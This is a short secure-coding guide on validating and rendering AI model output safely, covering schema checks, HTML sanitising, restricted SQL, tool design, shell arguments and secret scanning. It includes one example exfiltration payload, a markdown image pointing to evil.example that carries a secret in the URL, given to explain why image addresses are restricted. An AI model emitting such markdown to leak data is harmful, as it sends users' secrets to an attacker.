# At the destination

## Form and meaning

```python
from typing import Literal
from pydantic import BaseModel, ConfigDict, Field

class Refund(BaseModel):
    model_config = ConfigDict(extra="forbid")
    order_id: str = Field(pattern=r"^[0-9]{5}$")
    amount_cents: int = Field(gt=0, le=50_000)
    reason: Literal["damaged", "not_arrived", "wrong_item"]

def check(raw: str, user) -> Refund:
    refund = Refund.model_validate_json(raw)               # form
    order = orders.find(refund.order_id, owner=user.id)    # right: only own orders
    if order is None:
        raise NotAllowed("order not found")
    if refund.amount_cents > order.paid_cents - order.refunded_cents:   # meaning
        raise NotAllowed("more than paid")
    return refund
```

`user` comes from the login. Never from the output.

## Page

- As text: `textContent`, `{value}` in React. Done
- Markdown: turn into HTML, **then** clean (DOMPurify), list of allowed elements
- Pictures and links: only own addresses. Reason: `![x](https://evil.example/?d=SECRET)` is loaded by the browser by itself. Content security policy as a second wall
- Show links with their real address

## SQL by a model

1. Own user: only `SELECT`, only chosen views, rows by user (row level security)
2. One statement, parsed by a real parser, not by `startswith("select")`
3. `statement_timeout`, limit of rows
4. Show the question back: "I have counted: orders, May, without cancelled ones"

Better, if it is enough: the model only chooses from finished queries and fills in parameters.

## Tools

Each tool checks by itself: form, right, limit, state. As if the call came from the internet. Dangerous ones apart from harmless ones: `read_order` and `refund_order`, and not `order_action(type)`. See `tool-design`.

## Commands and files

No `shell=True` with text of a model. List: `["git", "log", "--", path]`, path checked: resolved, and inside the folder. Code that it writes: only in a closed box, `sandbox-setup`.

## Mail, chat

Receiver from the database. Subject without line breaks. Attachments only from the list of this case. Visible: "Written with AI support", where law or honesty demands it.

## The next model

Output of one is input of the other. An order can travel along with it. Only pass on fields from the schema, and no free text, where it is possible.

## Secrets

Search the output for known forms (keys, IBAN, numbers of cards) before it goes out. Last net. Better: the model never gets them.

---

*[CSA Agentic Factory](https://github.com/CrisSArenas/csa-agentic-factory) by Cristian Arenas. Copyright 2026. Keep this credit when you share or adapt it.*
